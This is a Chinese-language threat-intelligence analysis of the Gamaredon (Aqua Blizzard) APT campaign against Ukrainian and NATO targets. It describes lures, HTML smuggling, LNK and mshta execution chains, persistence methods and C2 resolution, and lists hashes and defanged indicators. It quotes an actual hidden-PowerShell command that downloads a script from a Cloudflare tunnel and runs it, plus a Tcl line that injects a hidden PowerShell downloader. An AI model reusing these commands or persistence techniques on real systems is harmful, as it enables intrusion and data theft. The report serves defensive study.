# [APT] Gamaredon Aqua Blizzard HTML走私与LNK多阶段定向渗透

* **攻击类型**：国家级 APT 鱼叉钓鱼与多阶段脚本定向渗透（司法传票/军政采购/人道援助诱饵 + `.html`/`.xhtml` HTML 走私释放 RAR/ZIP/7z 归档 + 膨胀 `.lnk` 快捷方式/远程模板 Word 文档触发 `mshta.exe` 与隐藏 PowerShell + 多态 VBScript 加载器 + Dead-drop/DoH/Cloudflare Tunnel 动态 C2 + U 盘/网络驱动器/PyInstaller 横向武器化）
* **活跃时间与地区**：2022 年 2 月至 2025 年 12 月持续高强度活跃（Unit 42 披露 2022 年 2 月俄乌冲突爆发后连续 10 个月行动；ESET 白皮书覆盖 2024 年全年，除 3 月外每月均发起鱼叉活动且下半年规模显著增大；本地多态 VBS 实样捕获于 2025-12-02） · 乌克兰政府与军事机构（2024 年专一针对乌克兰政军目标；2022 年 8 月 30 日亦曾使用英文诱饵企图渗透北约成员国大型炼油企业） · 关键定量指标：Unit 42 于 2022 年 10 个月内测绘出 **500+** 个新域名与 **200+** 个样本，俄外 122 个基础设施 IP 中 **63%** 位于 `AS14061`（DigitalOcean）、**29%** 位于 `AS20473`（The Constant Company），超 **96%** 域名注册及托管于俄罗斯 `reg[.]ru`（`AS 197695`）；ESET 统计其使用域名从 2022 年近 **700** 个、2023 年超 **500** 个缩减至 2024 年约 **200** 个（全面转向隧道与 Dead-drop），2024 年新开发 **6** 款工具（其中 `PteroDespair` 在两天内即出现 **21** 个实例）
* **涉事软件与样本**：
  * **归因组织与别名**：俄罗斯联邦安全局（FSB）第 18 信息安全中心关联组织 **Gamaredon**（又名 `Aqua Blizzard`、`Trident Ursa`、`UAC-0010`、`Primitive Bear`、`Shuckworm`）
  * **恶意家族与 2022–2024 工具链**：
    * 投递与下载器：`PteroLNK`（VBScript 第二/三变体与 PowerShell v5）、`PteroSand`、`PteroPSLoad`（`api.php`）、`PteroStew`、`PteroQuark`、`PteroWLoad`、`PteroGraphin`、`PteroTickle`、`PteroDespair`、`josephine`（2022 远控脚本）、`7ZSfxMod_x86.exe`、`myfile.exe`
    * 窃密与持久化载荷：`PteroVDoor`（6005/6015/6016/6000/2000 与 6004/6014/6006/6007/5000）、`PteroPSDoor`（7208/7209/7210/7211/7000/1000）、`PteroBox`（上传 Dropbox 并附带 `C:\Windows\System32\cacls.exe` 测试文件）、`PteroSig`（DPAPI 解密 `%APPDATA%\Signal\Local State` 密钥）、`PteroScout`、`PteroSteal`
  * **代表性公开样本哈希（SHA-256 / SHA-1）**：
    * 北约英文诱饵：`MilitaryassistanceofUkraine.htm`（`b1bc659006938eb5912832eb8412c609d2d875c001ab411d1b69d343515291b7`）、`Necessary_military_assistance.rar`（`0b63f6e7621421de9968d46de243ef769a343b61597816615222387c45df80ae`）、`List of necessary things for the provision of military humanitarian assistance to Ukraine.lnk`（`303abc6d8ab41cb00e3e7a2165ecc1e7fb4377ba46a9f4213a05f764567182e5`）
    * 2022 乌政军与远程模板样本：99.8 KB 膨胀 `.lnk`（`0d51b90457c85a0baa6304e1ffef2c3ea5dab3b9d27099551eef60389a34a89b`）、`presented.rtf` HTA（`3990c6e9522e11b30354090cd919258aabef599de26fc4177397b59abaf395c3`）、伪 SBU 招标 Word 文档（`c22b20cee83b0802792a683ea7af86230288837bb3857c02e242fb6769fa8b0c`）与远程模板 `along.rcs`（`007483ad49d90ac2cabe907eb5b3d7eef6a5473217c83b0fe99d087ee7b3f6b3`）、`7ZSfxMod_x86.exe`（`ac1f3a43447591c67159528d9c4245ce0b93b129845bed9597d1f39f68dbd72f` -> `19698.mov` `f488bd406f1293f7881dd0ade8d08f2b1358ddaf7c4af4d27d95f6f047339b3a`）、`myfile.exe`（`a79704074516589c8a6a20abd6a8bcbbcc5a39a5ddbca714fbbf5346d7035f42`）、C2 解析样本（`499b56f3809508fc3f06f0d342a330bcced94c040e84843784998f1112c78422`、`3e72981a45dc4bdaa178a3013710873ad90634729ffdd4b2c79c9a3a00f76f43`）
    * 2024 ESET 样本（SHA-1）：LNK `88233D3CB06DB2CAB05877D6804C6A3B77304491`、HTA `A474034BDC9EB6B97EB7616C2AC21DDAA0ECE153` / `B38A26AEE38FF137E4B12363FB08A31A0FDD686C`、`PteroPSLoad` `1F0516E1FE34A73504874A99B86A59832DA00632`、`PteroGraphin` `27A9C300DA75FD2ABF5EE4DF483774FFE1BDCAD3`、`PteroStew` `CFAE5B81DD0D351555AFA3990B3A9E873494A616`、`PteroBox` `1B05753A90FDE7EC9779730CD37DD2A0774B80F3`
  * **C2 与解析基础设施**：
    * 诱饵与载荷 URL：`hxxp://state-cip[.]org/arhiv`、`hxxps://admou[.]org/29.11_mou/presented.rtf`、`hxxp://relax.salary48.minhizo[.]ru/MAIL/gloomily/along.rcs`、`hxxp://<IP>/justly/CRONOS.icn?=Chr`
    * 隧道与 Worker：`niagara-silent-exterior-talent.trycloudflare[.]com`、`deny-webshots-hudson-verbal.trycloudflare[.]com`、`livelyfeather[.]ydqbg11598[.]workers[.]dev`（本地实样）
    * 假根域真子域与合法解析服务：`niobiumo[.]ru`（假指向 DoD IP `147.159.180[.]73`）vs `aaa.niobiumo[.]ru`（`64.227.67[.]175`）；`ip-api[.]com/csv/josephine71.alabarda.ru`；Telegram `t[.]me/s/dracarc` / `vzloms` / `templ36` / `vbs_run14`、`telegra.ph`、`teletype.in`、Codeberg、`filebin.net`、`nslookup.io`、`who.is`、`dnswatch.info`、`check-host.net`、`reverseip.domaintools.com`
    * 本地实样裸 IP C2：`hxxp://107[.]189[.]19[.]48`
  * **本地样本总库路径**：
    * `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon-Polymorphic-VBS_28431f09c871_28431f09c87116adacac29abcd65757f6416110c6ee880011664283ef9e1ec2c.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon-Polymorphic-VBS_28431f09c87116ad.vbs`（SHA-256 `28431f09c87116adacac29abcd65757f6416110c6ee880011664283ef9e1ec2c`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉邮件多入口投递与政军/司法/北约主题诱饵接触

* **行为序列与强迫交互**：
  1. **高频波次投递**：Gamaredon 每次鱼叉活动通常持续 1 至 5 天。在 2024 年（除 3 月外每月均有行动，下半年规模剧增），攻击者向乌克兰政府与军事机构发送携带 RAR/ZIP/7z 压缩包、`.html`/`.xhtml` 附件或伪装无害超链接（如 `hxxp://state-cip[.]org/arhiv`）的鱼叉邮件。
  2. **高权威性本土与盟友主题伪装**：
     * 针对乌克兰目标：冒充法院行政案件出庭传票（2024 年 10 月上传至 VirusTotal 的外部超链接型鱼叉邮件），或冒充乌克兰安全局国家学院（National Academy of Security Service of Ukraine）采购计算机设备的招标通知 Word 文档（2022 年 12 月样本，上传时 VT 检出率 0/61）。
     * 针对北约及周边目标：切换为英文军事/人道主义援助物资清单诱饵（如 `MilitaryassistanceofUkraine.htm` 与 `Necessary_military_assistance.rar`），企图渗透乌克兰与北约盟国机构。
* **真实诱骗原话 / 界面文案**：

> **【2024 年 10 月乌克兰法院传票主题鱼叉邮件正文原话（ESET 2024 白皮书英译还原）】**
> * `"In case No. 420/23015/24 (proceedings No. P/420/22956/24), a document \"Subpoena to appear in court in an administrative case\" was received."`（在案号 420/23015/24（诉讼号 P/420/22956/24）中，已收到一份《行政案件出庭传票》文件。）
>
> **【英文北约军事援助诱饵文件名（Unit 42 披露）】**
> * `Necessary_military_assistance.rar` -> `List of necessary things for the provision of military humanitarian assistance to Ukraine.lnk`（向乌克兰提供军事人道主义援助所需物资清单）

#### 阶段 2：HTML 走私本地重组归档与膨胀 `.lnk` / 远程模板 Word 诱点

* **行为序列与强迫交互**：
  1. **HTML 走私绕过网关拦截**：受害者点击邮件内的 `.html`/`.xhtml` 附件或链接后，页面内嵌脚本在本地浏览器侧解码 Base64 编码数据并模拟“文件下载”，直接释放内含恶意 `.lnk` 或 `.hta` 文件的压缩包，避开邮件安全网关的附件查杀。
  2. **膨胀 `.lnk` 与垃圾填充对抗分析**：受害者解压归档后，看到以公文、物资清单或法院通知命名的快捷方式（如 `0d51b904...` 体积高达 99.8 KB，比常规 `.lnk` 多出约 98 KB，内部填充大量无意义的 10 字符随机字符串干扰沙箱与逆向）。
  3. **无宏远程模板 Word 路径（2022–2023 初）与替代演化**：早期伪造 SBU 招标的 Word 文档本体不含任何宏代码，仅在打开瞬间自动向 `hxxp://relax.salary48.minhizo[.]ru/MAIL/gloomily/along.rcs` 请求远程 OLE 模板并执行宏载荷；ESET 2024 报告确认武器化已有 Word 文档的 `PteroDoc` 已于 2023 年 2 月弃用，`PteroTemplate` 则自 2023 年 5 月起收缩为仅武器化本机默认 `Normal.dotm` 模板以维持单机持久化。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段浏览器下载提示框的逐字文案。

#### 阶段 3：`mshta.exe` / 隐藏 PowerShell 启动、地理围栏过滤与隐蔽持久化

* **行为序列与强迫交互**：
  1. **双击 `.lnk` 触发多型执行链**：
     * **经典 `mshta.exe` 链**：快捷方式直接以远程 URL（如 `hxxps://admou[.]org/29.11_mou/presented.rtf`）作为命令行参数启动 `mshta.exe`，将伪装成 `.rtf` 扩展名的远程 HTA 文件下载执行，进而解码两段 Base64 编码的 VBScript，落地后门 `josephine`（写入 `%USERPROFILE%\josephine`）。
     * **2024 年 7 月起新增 PowerShell + 资源管理器掩护链**：部分 `.lnk` 改用 `powershell.exe -w hidden` 在后台拉取 Cloudflare 隧道托管的脚本，并同步调用 `explorer "/root,"` 弹出资源管理器窗口掩盖执行痕迹。
  2. **地理围栏与研究节点封锁**：载荷分发服务器严格校验访问源 IP，仅向乌克兰境内真实网络返回恶意脚本（屏蔽乌克兰境内的 ExpressVPN 与 NordVPN 出口节点；向 VirusTotal 等分析端返回 HTTP 200 状态码但正文长度为 `0` 字节的空响应）。
  3. **注册表、计划任务与隐蔽宿主持久化**：
     * 早期脚本写入计划任务（如每 5 分钟运行的 `Filmora.Complete`、`GetSynchronization-USA`）及注册表 `Run` 键（`telemetry`）；
     * 2024 年新工具大幅提升驻留隐蔽性：`PteroPSLoad` 在 2024 年 10 月更新中改为将超 8,000 字节 VBScript 落地 `%TEMP%\<数字>.vbs` 执行，较短载荷仍由 `MSScriptControl.ScriptControl.1` COM 对象按系统盘卷序列号 XOR 解密后内存运行；`PteroGraphin` 将 PowerShell 解释器复制为 `%APPDATA%\Exsel.exe` 并写入 `%APPDATA%\Microsoft\Excel\XLSTART\<random>.xla` 隐藏 Excel 宏插件每小时触发；`PteroStew` 将本体与 C2 隐藏在 `%USERPROFILE%\Pictures\desktop.ini` 的多个随机命名 NTFS 备用数据流（ADS）中；`PteroWLoad` 篡改 `HKCU\Software\WinRAR\Viewer\ExternalViewer` 键值，在用户用 WinRAR 打开特定后缀之外的文件时再次触发 `PteroSand`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

#### 阶段 4：Dead-drop / 隧道隐蔽 C2 通信、全介质武器化与涉密数据窃取

* **行为序列与强迫交互**：
  1. **多级容错与对抗分析的 C2 解析**：
     * **假根域真子域混淆**：如将主域名 `niobiumo[.]ru` 的 DNS 解析故意设为美国国防部 NIC 的无关 IP（`147.159.180[.]73`），实际仅对子域名（`aaa.niobiumo[.]ru`）返回真实控制 IP（`64.227.67[.]175`）。
     * **合法 Web/IM/DoH 绕过 DNS 审计**：利用 `ip-api[.]com/csv/...` 直接获取 IP，或以 WMI Ping（`<随机>decisive.hungzo[.]ru`、`THEN<随机>.ua-cip[.]org`）配合 Telegram 频道（`t[.]me/s/dracarc`、`vzloms`、`templ36`、`vbs_run14`，用正则 `==([0-9\@]+)==` 解析形如 `==104@248@36@191==` 的 IP）、`telegra.ph`（`*` 分隔 IP 与 Cloudflare 域，或像 `PteroGraphin` 创建专属页面以 3DES 传输 Base64 加密载荷）、`teletype.in`、Codeberg 仓库、Google/Cloudflare DoH 以及 `nslookup.io`/`check-host.net` 解析后端。2024 年起大量主力 C2 直接部署在 `trycloudflare.com` 隧道之后。
  2. **U 盘、网络共享与 PyInstaller 应用横向扩散**：
     * `PteroLNK`（VBScript 第二变体于 2024 年 2 月新增映射网络驱动器武器化，4 月加入数量检查并在 11 月篡改 `Explorer\Advanced` 的 `Hidden=2`、`ShowSuperHidden=0`、`HideFileExt=1`；第三变体于 7 月出现，隐藏 U 盘根目录所有文件夹并生成同名 `.lnk`，点击后先以 `explorer.exe` 打开真目录再以 `wscript.exe` 运行载荷；PowerShell v5 利用 `HKCU\Environment\UserInitMprLogonScript` 驻留并复制为 `bin.log`）。
     * `PteroTickle`（2024 年 3 月）扫描固定及可移动磁盘上 PyInstaller 打包的 Tkinter GUI 应用 `_internal/tcl/init.tcl`，追加后台 PowerShell 下载器命令，在受害者跨设备运行便携软件时实现横向扩散。
  3. **涉密文档、Signal 与云盘窃密**：`PteroPSDoor`（1000 版改用 `IO.FileSystemWatcher` 监听文件变更与 WMI `__InstanceCreationEvent` 监听 U 盘插入，跳过 162 字节含 `\~$` 的 Word 自动恢复临时文件）、`PteroVDoor`、`PteroBox`（外传 Dropbox 并在收尾上传 `C:\Windows\System32\cacls.exe` 作测试标记）与 `PteroSig`（使用 `[System.Security.Cryptography.ProtectedData]::Unprotect` 解密 `%APPDATA%\Signal\Local State` 中的 DPAPI 数据库密钥）持续外传政军涉密资产。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **2024 年 `.lnk` 隐藏资源管理器掩护命令行（ESET 2024 白皮书 Figure 3）**：
  ```powershell
  C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden start-job{explorer "/root,"};$r=iwr https://niagara-silent-exterior-talent.trycloudflare[.]com/index.php;$r.Content|powershell -noprofile -
  ```
* **`PteroTickle` 篡改 PyInstaller `_internal/tcl/init.tcl` 注入指令（ESET 2024 白皮书）**：
  ```tcl
  exec powershell.exe start-process powershell -ArgumentList '-WindowStyle hidden -ExecutionPolicy Bypass -File _internal/tcl/<downloader_filename> '
  ```
* **2022 年 `josephine` / `decisive` 等后门 HTTP 定制头指纹（Unit 42 披露）**：
  * 回连 URL 模式：`hxxp://<IP>/snhale<random>/index.html=?<random>`（备用 `/snquiries<random>/...`）及 `hxxp://<IP>/justly/CRONOS.icn?=Chr`
  * 定制 HTTP 头：在 `User-Agent` 末尾附加主机名、系统盘卷序列号与静态标识（如 `::/.josephine/.`、`;;/.insufficient/`、`;;/.snventor/.`、`;;/.justice/`），配合固定 `Cookie`（`frameS5V`、`defective`、`jealous`）与 `Accept-Language: ru-RU,ru;q=0.8,en-US;q=0.6,en;q=0.4`。
* **本地实测多态英文词变量 VBS 样本剖析（`28431f09c87116adacac29abcd65757f6416110c6ee880011664283ef9e1ec2c`）**：
  * **文件属性**：2025-12-02 捕获的 `payload.vbs`，实测大小 `180,667` 字节（`printable_ratio = 1.0` 全可读明文 VBScript）。
  * **多态字典变量与碎片拼装对抗**：全文变量名由随机英文词加 3 位数字字母后缀自动生成（如 `indifferentXZ3`、`miserableA2j`、`continentalGDW`、`coilG6C`），密集插入 `Int((4708 * Rnd) + 2878)` 等无意义算术运算与伪分支；核心对象名拆分为 1–2 字符拼装（如 `miserableA2j = miserableA2j + 'a' ... + 'do' ... + 'db'` 还原 `adodb`），并调用 `coilG6C.setRequestHeader` 与 `createobject().createelement()`。
  * **实测硬编码 C2 端点**：静态字节直接提取出裸 IP C2 `hxxp://107[.]189[.]19[.]48` 与 Cloudflare Workers 中继地址 `hxxps://livelyfeather[.]ydqbg11598[.]workers[.]dev`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ESET White Paper: Gamaredon in 2024](https://web-assets.esetstatic.com/wls/en/papers/white-papers/gamaredon-in-2024.pdf)
  * [Unit 42: Trident Ursa (Gamaredon) Analysis](https://unit42.paloaltonetworks.com/trident-ursa)
* **真实下载样本**：
  * `Gamaredon-Polymorphic-VBS`（`payload.vbs`）| SHA-256：`28431f09c87116adacac29abcd65757f6416110c6ee880011664283ef9e1ec2c` | 来源：`MalwareBazaar` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Gamaredon-Polymorphic-VBS_28431f09c871_28431f09c87116adacac29abcd65757f6416110c6ee880011664283ef9e1ec2c.zip`；解包实体：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Gamaredon-Polymorphic-VBS_28431f09c87116ad.vbs`
